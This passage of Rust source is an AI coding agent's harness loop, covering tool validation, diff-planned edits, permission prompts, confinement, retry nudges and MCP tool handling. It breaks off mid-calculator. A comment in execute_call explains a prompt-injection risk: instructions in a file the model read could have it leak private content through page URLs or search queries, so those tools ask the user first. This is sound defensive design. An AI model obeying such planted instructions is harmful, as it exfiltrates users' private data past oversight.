//! The agent harness loop. The model proposes tool calls; Rust validates them, plans edits with a
//! diff, asks the user when the permission posture says so, executes, trims the result, and feeds
//! it back. No network and no process code here: those come in through the `Llm` and `Host` traits.

use crate::permissions::{decide, Decision, Posture};
use crate::tools::{openai_tools_for, validate_named, Mode, ToolError, ToolFlags, ToolKind, ValidCall, MAX_TOOL_CALLS_PER_MESSAGE};
use crate::workspace::{DiffKind, DiffLine, Workspace, WritePlan};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;

pub const RESULT_MAX_CHARS: usize = 6000;

/// Card ids must be unique across runs and restarts: models may reuse ids like `call_0`.
fn unique_card_id(model_id: &str) -> String {
    use std::sync::atomic::{AtomicU64, Ordering};
    static SEQ: AtomicU64 = AtomicU64::new(0);
    let ms = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis()).unwrap_or(0);
    let safe: String = model_id.chars().filter(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '-').take(24).collect();
    format!("c{ms:x}-{}-{safe}", SEQ.fetch_add(1, Ordering::Relaxed))
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ToolCallReq {
    pub id: String,
    pub name: String,
    pub args: Value,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ChatMsg {
    /// system | user | assistant | tool
    pub role: String,
    pub content: String,
    #[serde(default)]
    pub tool_calls: Vec<ToolCallReq>,
    #[serde(default)]
    pub tool_call_id: Option<String>,
    /// Pictures for a user message, as `data:` URLs (sent to vision models as image parts).
    #[serde(default)]
    pub images: Vec<String>,
}

impl ChatMsg {
    pub fn new(role: &str, content: &str) -> Self {
        Self { role: role.into(), content: content.into(), tool_calls: vec![], tool_call_id: None, images: vec![] }
    }
}

/// Pictures travel in stored messages as `[[image: <file>]]` markers (the files live in the app's
/// data folder). Returns the text without markers and the file names in order.
pub fn split_image_markers(content: &str) -> (String, Vec<String>) {
    let mut names = Vec::new();
    let mut out = String::new();
    let mut rest = content;
    while let Some(i) = rest.find("[[image: ") {
        let after = &rest[i + 9..];
        match after.find("]]") {
            Some(j) if !after[..j].contains('\n') => {
                out.push_str(&rest[..i]);
                names.push(after[..j].to_string());
                rest = &after[j + 2..];
            }
            _ => {
                out.push_str(&rest[..i + 9]);
                rest = after;
            }
        }
    }
    out.push_str(rest);
    (out.trim().to_string(), names)
}

/// Turn stored messages into the conversation history sent to the model:
/// - user and assistant text are kept;
/// - in Code mode, finished tool steps become a short note (so the model remembers what it already read,
///   changed or ran in earlier turns, without the full output);
/// - messages from the same side in a row are merged, because several chat templates (Gemma, Mistral and
///   others) refuse a conversation whose roles do not alternate. That happens after a failed answer, or when
///   an answer was split around tool calls.
pub fn history_from_stored(rows: &[(String, String)], code_mode: bool) -> Vec<ChatMsg> {
    let mut out: Vec<ChatMsg> = Vec::new();
    for (role, content) in rows {
        let (role, text) = match role.as_str() {
            "user" | "assistant" => (role.as_str(), content.clone()),
            "tool" if code_mode => match serde_json::from_str::<ToolCard>(content) {
                Ok(card) => match tool_note(&card) {
                    Some(n) => ("assistant", n),
                    None => continue,
                },
                Err(_) => continue,
            },
            _ => continue,
        };
        if text.trim().is_empty() {
            continue;
        }
        match out.last_mut() {
            Some(last) if last.role == role => {
                last.content.push_str(if role == "assistant" && text.starts_with('[') { "\n" } else { "\n\n" });
                last.content.push_str(&text);
            }
            _ => out.push(ChatMsg::new(role, &text)),
        }
    }
    out
}

fn tool_note(card: &ToolCard) -> Option<String> {
    let what = card.summary.clone().unwrap_or_else(|| card.name.clone());
    let what: String = what.chars().take(160).collect();
    let state = match card.status {
        CardStatus::Done => match &card.diff {
            Some(d) => { let (a, r) = diff_counts(d); format!("done, +{a} -{r}") }
            None => "done".into(),
        },
        CardStatus::Error => "failed".into(),
        CardStatus::Rejected => "rejected by the user".into(),
        CardStatus::Undone => "undone by the user".into(),
        CardStatus::Running | CardStatus::PendingApproval => "interrupted".into(),
    };
    if card.name == "todo" {
        return None;
    }
    Some(format!("[Earlier step: {what} ({state})]"))
}

#[derive(Debug, Clone, Default)]
pub struct LlmReply {
    pub content: String,
    pub tool_calls: Vec<ToolCallReq>,
    pub tokens: u32,
    /// Time spent writing tokens (not reading the prompt, not running tools), for an honest speed figure.
    pub gen_ms: u64,
    /// The answer stopped because it hit the length limit (offer "Continue").
    pub truncated: bool,
    /// Tokens the engine read for this request (the whole conversation so far), when it reports them.
    pub prompt_tokens: u32,
}

/// Streamed pieces of a model reply.
pub enum Delta<'a> {
    /// Part of the answer.
    Text(&'a str),
    /// Part of the model's reasoning ("thinking"), shown separately.
    Think(&'a str),
}

pub trait Llm {
    /// `tools` is `None` when the model must answer in plain text.
    fn complete(&mut self, msgs: &[ChatMsg], tools: Option<&Value>, on_delta: &mut dyn FnMut(Delta)) -> Result<LlmReply, String>;
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CardStatus {
    PendingApproval,
    Running,
    Done,
    Rejected,
    Error,
    /// The edit was applied and later undone by the user.
    Undone,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ToolCard {
    pub id: String,
    pub name: String,
    pub args: BTreeMap<String, String>,
    pub status: CardStatus,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub summary: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub output: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub diff: Option<Vec<DiffLine>>,
    /// A picture the step produced for the user (a browser screenshot): the file name of a stored chat picture.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub image: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Source {
    pub title: String,
    pub url: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum StreamEvent {
    Token { text: String },
    /// Reasoning text from a thinking model.
    Think { text: String },
    /// The user's message was stored with this id (so the UI can offer "edit").
    Saved { id: i64 },
    /// The current assistant text segment ended (a tool call follows).
    Break,
    /// Web sources for the UI to show as chips. The model never sees URLs.
    Sources { items: Vec<Source> },
    Tool { card: ToolCard },
    Done {
        tokens: u32,
        tps: f32,
        ms: u64,
        #[serde(default)]
        truncated: bool,
        /// Tokens in the context window now (0 when the engine did not say).
        #[serde(default)]
        context: u32,
    },
    Error { message: String },
    /// The agent is re-prompting or retrying a step (stalled, empty, looping or unfinished): shown as a status line.
    Retry { attempt: u32, max: u32, reason: String },
    /// A status line from the app (for example "the conversation was compacted").
    Notice { text: String },
}

/// A tool provided from outside the app (an MCP server the user added). Never part of the built-in set;
/// the user turns each server on, and every call asks for approval unless the posture is Full or the
/// server is marked as trusted.
#[derive(Debug, Clone)]
pub struct ExternalTool {
    /// Function name shown to the model (letters, digits, `_`, `-`).
    pub name: String,
    pub description: String,
    /// JSON Schema of the arguments.
    pub schema: Value,
    /// Name of the server, for the card.
    pub server: String,
    /// The server is marked as trusted (no approval needed except in Plan mode).
    pub trusted: bool,
}

pub const MAX_EXTERNAL_TOOLS: usize = 24;

pub trait Host {
    /// Tools from connected MCP servers (empty by default).
    fn external_tools(&mut self) -> Vec<ExternalTool> {
        vec![]
    }
    fn call_external(&mut self, _name: &str, _args: &Value) -> Result<String, String> {
        Err("this tool is not available".into())
    }
    fn emit(&mut self, ev: &StreamEvent);
    /// Blocks until the user decides. `card` carries the diff or command.
    fn approve(&mut self, card: &ToolCard) -> bool;
    fn cancelled(&self) -> bool;
    /// Called after a file change was written, so the app can keep what is needed to undo it.
    fn on_applied(&mut self, _card: &ToolCard, _plan: &WritePlan) {}
    fn run_command(&mut self, command: &str) -> Result<String, String>;
    /// Fully restricted mode is on for this run: commands run with home, temp and caches moved inside the project folder.
    fn set_confined(&mut self, _on: bool) {}
    /// Run JavaScript in the sandbox. Hosts without a sandbox may leave the default.
    fn run_code(&mut self, _code: &str) -> Result<String, String> {
        Err("the code interpreter is not available".into())
    }
    fn web_search(&mut self, query: &str) -> Result<String, String>;
    fn fetch_page(&mut self, url: &str) -> Result<String, String>;
    /// The AI browser: `action` is the tool name (browser_open, browser_read, browser_click, browser_type, browser_screenshot).
    fn browser(&mut self, _action: &str, _args: &[String]) -> Result<String, String> {
        Err("the AI browser is not available".into())
    }
    /// The helper model (sub-agent): a small second model does read-only work for the main one and returns a short report.
    fn helper(&mut self, _task: &str) -> Result<String, String> {
        Err("the helper model is not available".into())
    }
    /// A picture the last tool call produced for the user (a stored picture's file name), shown on its card (taken once).
    fn take_card_image(&mut self) -> Option<String> {
        None
    }
    /// A picture the last browser call produced for a vision model (taken once).
    fn take_browser_image(&mut self) -> Option<String> {
        None
    }
}

#[derive(Debug, Default)]
pub struct Outcome {
    pub final_text: String,
    pub tool_calls: usize,
    pub tokens: u32,
    pub gen_ms: u64,
    pub truncated: bool,
    pub cancelled: bool,
    /// How full the context window is after the last request: its prompt plus what was written.
    pub context_tokens: u32,
    /// How many times the agent re-prompted or retried a step on its own.
    pub recoveries: usize,
}

/// A reply that keeps repeating itself (a model stuck in a loop).
pub fn is_repetitive(text: &str) -> bool {
    let chars: Vec<char> = text.trim().chars().collect();
    if chars.len() < 240 { return false; }
    let tail: String = chars[chars.len() - 60..].iter().collect();
    text.matches(tail.as_str()).count() >= 4
}

/// Text that announces an action instead of doing it ("Let me read the file:") and then stops.
pub fn announces_action(text: &str) -> bool {
    let t = text.trim();
    if t.is_empty() || t.chars().count() > 400 || t.contains('?') { return false; }
    let l = t.to_lowercase();
    t.ends_with(':') || ["let me ", "i'll ", "i will ", "now i ", "next, i", "next i ", "i am going to ", "i'm going to ", "first, i"].iter().any(|s| l.starts_with(s))
}

/// True when a task list written with the `todo` tool still has open items ("[ ]" or "[~]").
pub fn has_open_todos(items: &str) -> bool {
    items.lines().any(|l| { let l = l.trim_start().trim_start_matches(['-', '*']).trim_start(); l.starts_with("[ ]") || l.starts_with("[~]") })
}

/// The command that checks a project (tests), found from its files. None when nothing is recognised.
pub fn detect_check_command(root: &std::path::Path) -> Option<&'static str> {
    if root.join("Cargo.toml").is_file() { return Some("cargo test"); }
    if std::fs::read_to_string(root.join("package.json")).map(|t| t.contains("\"test\"")).unwrap_or(false) { return Some("npm test"); }
    if root.join("pyproject.toml").is_file() || root.join("pytest.ini").is_file() || root.join("setup.py").is_file() { return Some("pytest"); }
    if root.join("go.mod").is_file() { return Some("go test ./..."); }
    None
}

/// The engine rejected what the model wrote (it could not parse a tool call), not a network or engine failure.
fn is_bad_output(e: &str) -> bool {
    let l = e.to_lowercase();
    l.contains("does not match the expected") || l.contains("failed to parse") || l.contains("parse tool") || l.contains("invalid tool call") || l.contains("could not parse")
}

fn is_transient(e: &str) -> bool {
    let l = e.to_lowercase();
    ["stalled", "ended unexpectedly", "timed out", "timeout", "connection", "reset"].iter().any(|k| l.contains(k))
}

pub fn truncate_for_context(s: &str) -> String {
    if s.chars().count() <= RESULT_MAX_CHARS {
        return s.to_string();
    }
    let head: String = s.chars().take(RESULT_MAX_CHARS).collect();
    format!("{head}\n[output cut at {RESULT_MAX_CHARS} characters]")
}

fn card_for(id: &str, call: &ValidCall) -> ToolCard {
    let args: BTreeMap<String, String> = crate::tools::spec(call.name)
        .map(|s| s.params.iter().zip(call.args.iter()).map(|(k, v)| ((*k).to_string(), v.clone())).collect())
        .unwrap_or_default();
    ToolCard { id: id.into(), name: call.name.into(), args, status: CardStatus::Running, summary: None, output: None, diff: None, image: None }
}

fn summary_for(call: &ValidCall) -> String {
    let a0 = call.args.first().map(String::as_str).unwrap_or("");
    match call.name {
        "read_file" => format!("Read {a0}"),
        "list_dir" => format!("List {a0}"),
        "glob" => format!("Find files {a0}"),
        "project_map" => "Look at the project".to_string(),
        "grep" => format!("Search for \"{a0}\""),
        "edit_file" => format!("Edit {a0}"),
        "write_file" => format!("Write {a0}"),
        "run_command" => format!("Run {a0}"),
        "web_search" => format!("Search the web: {a0}"),
        "fetch_page" => format!("Read page {a0}"),
        "helper" => format!("Ask the helper model: {a0}"),
        "browser_open" => format!("Open in browser: {a0}"),
        "browser_read" => "Read the browser page".to_string(),
        "browser_click" => format!("Click \"{a0}\" in the browser"),
        "browser_type" => format!("Type into \"{a0}\" in the browser"),
        "browser_screenshot" => "Looking at the page (screenshot)".to_string(),
        "browser_tab" => format!("Browser tabs: {a0}"),
        "browser_scroll" => format!("Scroll the browser page {a0}"),
        "browser_press" => format!("Press {a0} in the browser"),
        "calculator" => format!("Calculate {a0}"),
        "run_code" => "Run code".to_string(),
        "todo" => "Update the task list".to_string(),
        other => other.to_string(),
    }
}

pub fn run_agent(llm: &mut dyn Llm, host: &mut dyn Host, ws: &Workspace, mode: Mode, posture: Posture, max_steps: usize, msgs: &mut Vec<ChatMsg>) -> Result<Outcome, String> {
    run_agent_with(llm, host, ws, mode, posture, max_steps, ToolFlags::default(), msgs)
}

#[allow(clippy::too_many_arguments)]
pub fn run_agent_with(llm: &mut dyn Llm, host: &mut dyn Host, ws: &Workspace, mode: Mode, posture: Posture, max_steps: usize, flags: ToolFlags, msgs: &mut Vec<ChatMsg>) -> Result<Outcome, String> {
    let mut out = Outcome::default();
    host.set_confined(posture == Posture::Locked);
    let max_steps = max_steps.max(1);
    let mut seen: BTreeMap<String, usize> = BTreeMap::new();
    let mut invalid_streak = 0usize;
    let mut limit_told = false;
    let mut ext = host.external_tools();
    ext.truncate(MAX_EXTERNAL_TOOLS);
    let tools = {
        let mut t = openai_tools_for(mode, flags);
        if let Value::Array(a) = &mut t {
            for e in &ext {
                let desc: String = e.description.chars().take(200).collect();
                a.push(serde_json::json!({"type": "function", "function": {"name": e.name, "description": desc, "parameters": e.schema}}));
            }
        }
        t
    };
    let mut steps = 0usize;
    let mut open_todos = false;
    // A search that found results, with no page read since: a second search is usually a loop (small models search again and
    // again instead of opening the result that has the answer). The model is pointed at fetch_page instead.
    let mut searched_unread = false;
    // Self-check: after changing files the agent is asked once to run the project's tests before it finishes.
    let mut edited = false;
    let mut verify_asked = false;
    let check_cmd = if mode == Mode::Code { ws.roots().first().and_then(|r| detect_check_command(r)) } else { None };
    let max_rec = flags.recoveries;
    // One step back: tell the user, count it, and stop when the budget is used up.
    macro_rules! recover {
        ($reason:expr) => {{
            out.recoveries += 1;
            host.emit(&StreamEvent::Retry { attempt: out.recoveries as u32, max: max_rec as u32, reason: $reason.to_string() });
        }};
    }

    loop {
        if host.cancelled() {
            out.cancelled = true;
            return Ok(out);
        }
        // A broken tool call is retried (the model gets the error and fixes it); only four in a row switch tools off.
        // Chat: at most MAX_TOOL_CALLS_PER_MESSAGE tool calls for the whole message (not per step).
        let chat_cap = mode == Mode::Chat && out.tool_calls >= MAX_TOOL_CALLS_PER_MESSAGE;
        let force_text = steps >= max_steps || invalid_streak >= 4 || chat_cap;
        if force_text && !limit_told {
            // Say why the tools stop, so the model ends with a useful answer instead of going silent or looping.
            limit_told = true;
            let why = if chat_cap { format!("You have used all {MAX_TOOL_CALLS_PER_MESSAGE} tool calls for this message.") } else if steps >= max_steps { format!("You have used all {max_steps} tool steps for this message.") } else { "Your last tool calls were not valid.".to_string() };
            msgs.push(ChatMsg::new("user", &format!("{why} No more tools now. Answer with what you have: what you found or did, what is still open, and that the user can type \"continue\" to go on.")));
        }
        // Near the end of the context window: shorten old tool results so the run can go on.
        if flags.ctx_tokens > 0 { crate::compact::clear_stale_results(msgs, flags.ctx_tokens); crate::compact::shrink_tool_results(msgs, flags.ctx_tokens * 80 / 100); }
        let result = {
            let mut on_delta = |d: Delta| match d {
                Delta::Text(t) => host.emit(&StreamEvent::Token { text: t.to_string() }),
                Delta::Think(t) => host.emit(&StreamEvent::Think { text: t.to_string() }),
            };
            llm.complete(msgs, if force_text { None } else { Some(&tools) }, &mut on_delta)
        };
        let mut reply = match result {
            Ok(r) => r,
            // A stalled or dropped request is tried again (the model keeps its place: nothing was added to the history).
            Err(e) if out.recoveries < max_rec && is_transient(&e) && !host.cancelled() => {
                recover!(format!("the engine stopped answering ({e})"));
                host.emit(&StreamEvent::Break);
                continue;
            }
            // The engine could not read the model's output (usually a broken tool call): ask again instead of stopping.
            // After two of these, tools are switched off so the model answers in words.
            Err(e) if out.recoveries < max_rec && is_bad_output(&e) && !host.cancelled() => {
                recover!("the reply could not be read (a broken tool call)".to_string());
                host.emit(&StreamEvent::Break);
                invalid_streak += 2;
                msgs.push(ChatMsg::new("user", "Your last reply could not be read (a broken tool call). Try again: call one tool with valid JSON arguments, or answer in words."));
                continue;
            }
            Err(e) => return Err(e),
        };
        out.tokens += reply.tokens;
        out.gen_ms += reply.gen_ms;
        out.truncated = reply.truncated;
        if reply.prompt_tokens > 0 { out.context_tokens = reply.prompt_tokens + reply.tokens; }
        // A model without native tool calling may write the call as text. Pick it up, but only for tools
        // that exist (a JSON answer that merely has a "name" field stays an answer).
        if reply.tool_calls.is_empty() && !force_text {
            let (found, rest) = crate::tools::parse_text_tool_calls(&reply.content);
            let known: Vec<ToolCallReq> = found
                .into_iter()
                .filter(|(n, _)| crate::tools::spec(crate::tools::canonical_name(n)).is_some() || ext.iter().any(|e| &e.name == n))
                .enumerate()
                .map(|(i, (name, args))| ToolCallReq { id: format!("text_{steps}_{i}"), name, args })
                .collect();
            if !known.is_empty() {
                reply.tool_calls = known;
                reply.content = rest;
            }
        }
        // A reply that is going nowhere is not accepted as the answer: say what is wrong and let the model try again.
        // Once the tool steps are used up, a reply that is only a tool call written as text says nothing to the user: it counts as empty.
        if force_text {
            let (calls, rest) = crate::tools::parse_text_tool_calls(&reply.content);
            if !calls.is_empty() { reply.content = rest; }
        }
        // After the tool steps run out, only an empty reply is sent back: the model must still answer in words.
        if reply.tool_calls.is_empty() && (!force_text || reply.content.trim().is_empty()) && !reply.truncated && out.recoveries < max_rec && !host.cancelled() {
            let nudge: Option<(&str, String)> = if reply.content.trim().is_empty() && force_text {
                Some(("empty reply", "Your last reply was empty. No more tools now: write your answer in words, from what you already know.".into()))
            } else if reply.content.trim().is_empty() {
                Some(("empty reply", "Your last reply was empty. Continue the task: call a tool, or give your answer in words.".into()))
            } else if is_repetitive(&reply.content) {
                Some(("repeating itself", "You were repeating yourself. Stop, and give a short different answer, or call the next tool.".into()))
            } else if mode == Mode::Code && announces_action(&reply.content) {
                Some(("said it would act but did not", "You said what you would do but did not do it. Do it now: call the tool.".into()))
            } else if let Some(cmd) = check_cmd.as_ref().filter(|_| mode == Mode::Code && edited && !verify_asked) {
                verify_asked = true;
                Some(("checking the changes", format!("You changed files but did not check them. Run `{cmd}` and fix any failure before you finish.")))
            } else if mode == Mode::Code && open_todos {
                Some(("task list not finished", "Your task list still has open items. Continue with the next one (call a tool), or mark it done and answer.".into()))
            } else { None };
            if let Some((why, text)) = nudge {
                recover!(why);
                host.emit(&StreamEvent::Break);
                let kept: String = reply.content.chars().take(300).collect();
                msgs.push(ChatMsg { role: "assistant".into(), content: if kept.trim().is_empty() { "…".into() } else { kept }, tool_calls: vec![], tool_call_id: None, images: vec![] });
                msgs.push(ChatMsg { role: "user".into(), content: text, tool_calls: vec![], tool_call_id: None, images: vec![] });
                continue;
            }
        }
        msgs.push(ChatMsg { role: "assistant".into(), content: reply.content.clone(), tool_calls: reply.tool_calls.clone(), tool_call_id: None, images: vec![] });

        if reply.tool_calls.is_empty() || force_text {
            if reply.content.trim().is_empty() {
                // Retries did not help: say so instead of leaving an empty answer.
                let msg = "I got stuck and could not continue. Press Retry, or rephrase the request.";
                host.emit(&StreamEvent::Token { text: msg.into() });
                reply.content = msg.into();
            }
            out.final_text = reply.content;
            return Ok(out);
        }
        steps += 1;
        host.emit(&StreamEvent::Break);

        for (i, req) in reply.tool_calls.iter().enumerate() {
            if host.cancelled() {
                out.cancelled = true;
                return Ok(out);
            }
            let result = if i >= MAX_TOOL_CALLS_PER_MESSAGE || (mode == Mode::Chat && out.tool_calls >= MAX_TOOL_CALLS_PER_MESSAGE) {
                "Skipped: the tool call limit for this message is reached. Answer with what you have.".to_string()
            } else {
                // Only calls that run count towards the limit: a broken call the model then fixes does not use up a step.
                let card_id = unique_card_id(&req.id);
                if let Some(et) = ext.iter().find(|e| e.name == req.name) {
                    let r = run_external(host, posture, &card_id, et, &req.args);
                    if r.1 { invalid_streak += 1; } else { invalid_streak = 0; out.tool_calls += 1; }
                    msgs.push(ChatMsg { role: "tool".into(), content: truncate_for_context(&r.0), tool_calls: vec![], tool_call_id: Some(req.id.clone()), images: vec![] });
                    continue;
                }
                let canonical = crate::tools::canonical_name(&req.name);
                let checked = if flags.allows(canonical) { validate_named(mode, &req.name, &req.args) } else { Err(ToolError::WrongMode(req.name.clone())) };
                match checked {
                    Err(e) => {
                        invalid_streak += 1;
                        let mut card = ToolCard { id: card_id.clone(), name: req.name.clone(), args: BTreeMap::new(), status: CardStatus::Error, summary: Some(format!("Invalid call to {}", req.name)), output: Some(e.to_string()), diff: None, image: None };
                        card.args.insert("error".into(), e.to_string());
                        host.emit(&StreamEvent::Tool { card });
                        format!("Invalid tool call: {e}. Fix the arguments and try again.")
                    }
                    Ok(call) if call.name == "web_search" && searched_unread && flags.allows("fetch_page") => {
                        "You already have search results above. Do not search again: call fetch_page on the link that best answers the question, then answer from that page.".to_string()
                    }
                    Ok(call) => {
                        invalid_streak = 0;
                        out.tool_calls += 1;
                        if call.name == "edit_file" || call.name == "write_file" { edited = true; }
                        if call.name == "run_command" { edited = false; }
                        if call.name == "todo" { open_todos = call.args.first().map(|a| has_open_todos(a)).unwrap_or(false); }
                        let key = format!("{}:{:?}", call.name, call.args);
                        let n = seen.entry(key).or_insert(0);
                        *n += 1;
                        if *n > 2 {
                            "You already did this exact step. Try something different, or answer now.".to_string()
                        } else {
                            let r = execute_call(host, ws, posture, &card_id, &call);
                            match call.name {
                                "web_search" => searched_unread = !(r.starts_with("Error") || r.starts_with("No results") || r.starts_with("Denied") || r.starts_with("The user rejected")),
                                "fetch_page" | "browser_open" => searched_unread = false,
                                _ => {}
                            }
                            r
                        }
                    }
                }
            };
            msgs.push(ChatMsg { role: "tool".into(), content: truncate_for_context(&result), tool_calls: vec![], tool_call_id: Some(req.id.clone()), images: vec![] });
            // A screenshot can only travel in a user message: hand it over right after the tool result.
            if let Some(img) = host.take_browser_image() {
                msgs.push(ChatMsg { role: "user".into(), content: "This is the screenshot of the browser page you asked for.".into(), tool_calls: vec![], tool_call_id: None, images: vec![img] });
            }
        }
    }
}

/// Run one MCP tool call: check the arguments against the tool's schema, apply the permission posture,
/// call the server. Returns the text for the model and whether the call itself was invalid.
fn run_external(host: &mut dyn Host, posture: Posture, id: &str, et: &ExternalTool, args: &Value) -> (String, bool) {
    let label = format!("{} · {}", et.server, et.name);
    let shown: BTreeMap<String, String> = match args {
        Value::Object(m) => m.iter().map(|(k, v)| (k.clone(), match v { Value::String(s) => s.clone(), o => o.to_string() })).collect(),
        _ => BTreeMap::new(),
    };
    let mut card = ToolCard { id: id.into(), name: et.name.clone(), args: shown, status: CardStatus::Running, summary: Some(label), output: None, diff: None, image: None };
    let parsed: Value = match args { Value::String(s) => serde_json::from_str(s).unwrap_or(Value::Null), o => o.clone() };
    if let Err(e) = crate::tools::validate_schema_args(&et.schema, &parsed) {
        card.status = CardStatus::Error;
        card.output = Some(e.clone());
        host.emit(&StreamEvent::Tool { card });
        return (format!("Invalid tool call: {e}. Fix the arguments and try again."), true);
    }
    match crate::permissions::decide_external(posture, et.trusted) {
        Decision::Deny(reason) => {
            card.status = CardStatus::Rejected;
            card.output = Some(reason.clone());
            host.emit(&StreamEvent::Tool { card });
            return (format!("Denied: {reason}"), false);
        }
        Decision::Ask => {
            card.status = CardStatus::PendingApproval;
            host.emit(&StreamEvent::Tool { card: card.clone() });
            if !host.approve(&card) {
                card.status = CardStatus::Rejected;
                card.output = Some("Rejected by you.".into());
                host.emit(&StreamEvent::Tool { card });
                return ("The user rejected this action. Do not retry it; ask what they want instead.".into(), false);
            }
        }
        Decision::Allow => {}
    }
    card.status = CardStatus::Running;
    host.emit(&StreamEvent::Tool { card: card.clone() });
    let r = host.call_external(&et.name, &parsed);
    match r {
        Ok(t) => { card.status = CardStatus::Done; card.output = Some(truncate_for_context(&t)); host.emit(&StreamEvent::Tool { card }); (t, false) }
        Err(e) => { card.status = CardStatus::Error; card.output = Some(e.clone()); host.emit(&StreamEvent::Tool { card }); (format!("Tool failed: {e}"), false) }
    }
}

fn refuse(host: &mut dyn Host, mut card: ToolCard, reason: String) -> String {
    card.status = CardStatus::Rejected;
    card.output = Some(reason.clone());
    host.emit(&StreamEvent::Tool { card });
    format!("Denied: {reason}")
}

fn execute_call(host: &mut dyn Host, ws: &Workspace, posture: Posture, id: &str, call: &ValidCall) -> String {
    let mut card = card_for(id, call);
    card.summary = Some(summary_for(call));
    // The user sees where a command runs (the approval card shows it with the full command).
    if call.name == "run_command" { if let Some(r) = ws.roots().first() { card.args.insert("folder".into(), r.display().to_string()); } }
    // Fully restricted mode: a command that names anything outside the project folder is refused before it is even offered for approval.
    if posture == Posture::Locked && call.kind == ToolKind::Exec {
        if let Err(reason) = crate::confine::check_command(&call.args[0], ws) { return refuse(host, card, reason); }
    }

    // Plan writes first so the user can see the diff before deciding.
    let mut plan: Option<WritePlan> = None;
    if call.kind == ToolKind::Write {
        let planned = if call.name == "edit_file" { ws.plan_edit(&call.args[0], &call.args[1], &call.args[2]) } else { ws.plan_write(&call.args[0], &call.args[1]) };
        match planned {
            Ok(p) => {
                card.diff = Some(p.diff.clone());
                plan = Some(p);
            }
            Err(e) => return fail(host, card, e.to_string()),
        }
    }

    let command = if call.kind == ToolKind::Exec { Some(call.args[0].as_str()) } else { None };
    let mut decision = decide(posture, call.kind, command);
    // In Code mode the model has read private files, and a file it read may contain instructions to send that
    // content out inside a web address. So opening a page asks first there, unless the user chose Full access.
    // The same goes for a new browser tab with an address, and for a web search (the query itself can carry the content).
    let sends_out = match call.name {
        "fetch_page" | "browser_open" | "web_search" => true,
        "browser_tab" => { let a = call.args.first().map(|a| a.trim().to_lowercase()).unwrap_or_default(); (a.starts_with("new ") || a.starts_with("open ")) && a.split_whitespace().nth(1).is_some() }
        _ => false,
    };
    if sends_out && !ws.roots().is_empty() && posture != Posture::Full {
        decision = Decision::Ask;
    }
    match decision {
        Decision::Deny(reason) => {
            card.status = CardStatus::Rejected;
            card.output = Some(reason.clone());
            host.emit(&StreamEvent::Tool { card });
            return format!("Denied: {reason}");
        }
        Decision::Ask => {
            card.status = CardStatus::PendingApproval;
            host.emit(&StreamEvent::Tool { card: card.clone() });
            if !host.approve(&card) {
                card.status = CardStatus::Rejected;
                card.output = Some("Rejected by you.".into());
                host.emit(&StreamEvent::Tool { card });
                return "The user rejected this action. Do not retry it; ask what they want instead.".to_string();
            }
        }
        Decision::Allow => {}
    }
    card.status = CardStatus::Running;
    host.emit(&StreamEvent::Tool { card: card.clone() });

    let result: Result<String, String> = match call.name {
        "read_file" => ws.read_file(&call.args[0]).map(|(t, cut)| if cut { format!("{t}\n[file cut]") } else { t }).map_err(|e| e.to_string()),
        "list_dir" => ws.list_dir(&call.args[0]).map(|v| v.into_iter().map(|e| if e.is_dir { format!("{}/", e.name) } else { e.name }).collect::<Vec<_>>().join("\n")).map_err(|e| e.to_string()),
        "glob" => Ok(ws.glob(&call.args[0]).join("\n")),
        "project_map" => Ok(ws.project_map(120)),
        "grep" => Ok(ws.grep(&call.args[0]).join("\n")),
        "edit_file" | "write_file" => {
            let p = plan.as_ref().expect("planned above");
            match ws.apply(p) {
                Ok(()) => {
                    host.on_applied(&card, p);
                    Ok(format!("Done: {} (+{} -{})", p.display, p.added, p.removed))
                }
                Err(e) => Err(e.to_string()),
            }
        }
        "run_command" => host.run_command(&call.args[0]),
        "run_code" => host.run_code(&call.args[0]),
        "todo" => {
            let items = crate::tools::parse_todo(&call.args[0]);
            if items.is_empty() { Err("The task list is empty. Write one task per line, like [ ] read the file.".into()) }
            else { Ok(format!("Task list saved: {} tasks, {} done.", items.len(), items.iter().filter(|i| i.0 == crate::tools::TodoState::Done).count())) }
        }
        "web_search" => host.web_search(&call.args[0]),
        "fetch_page" => host.fetch_page(&call.args[0]),
        n if n.starts_with("browser_") => host.browser(n, &call.args),
        "helper" => host.helper(&call.args[0]),
        "calculator" => eval_expr(&call.args[0]).map(|v| v.to_string()),
        other => Err(format!("tool not implemented: {other}")),
    };
    match result {
        Ok(text) => {
            card.status = CardStatus::Done;
            card.output = Some(truncate_for_context(&text));
            card.image = host.take_card_image();
            host.emit(&StreamEvent::Tool { card });
            if text.is_empty() { "(no output)".into() } else { text }
        }
        Err(e) => fail(host, card, e),
    }
}

fn fail(host: &mut dyn Host, mut card: ToolCard, msg: String) -> String {
    card.status = CardStatus::Error;
    card.output = Some(msg.clone());
    host.emit(&StreamEvent::Tool { card });
    format!("Error: {msg}")
}

/// Small exact calculator: + - * / ^ and parentheses. No variables, no functions.
pub fn eval_expr(s: &str) -> Result<f64, String> {
    struct P<'a> { b: &'a [u8], i: usize }
    impl P<'_> {
        fn ws(&mut self) { while self.i < self.b.len() && self.b[self.i] == b' ' { self.i += 1; } }
        fn peek(&mut self) -> Option<u8> { self.ws(); self.b.get(self.i).copied() }
        fn expr(&mut self) -> Result<f64, String> {
            let mut v = self.term()?;
            while let Some(c) = self.peek() {
                if c == b'+' { self.i += 1; v += self.term()?; } else if c == b'-' { self.i += 1; v -= self.term()?; } else { break; }
            }
            Ok(v)
        }
        fn term(&mut self) -> Result<f64, String> {
            let mut v = self.pow()?;
            while let Some(c) = self.peek() {
                if c == b'*' { self.i += 1; v *= self.pow()?; }
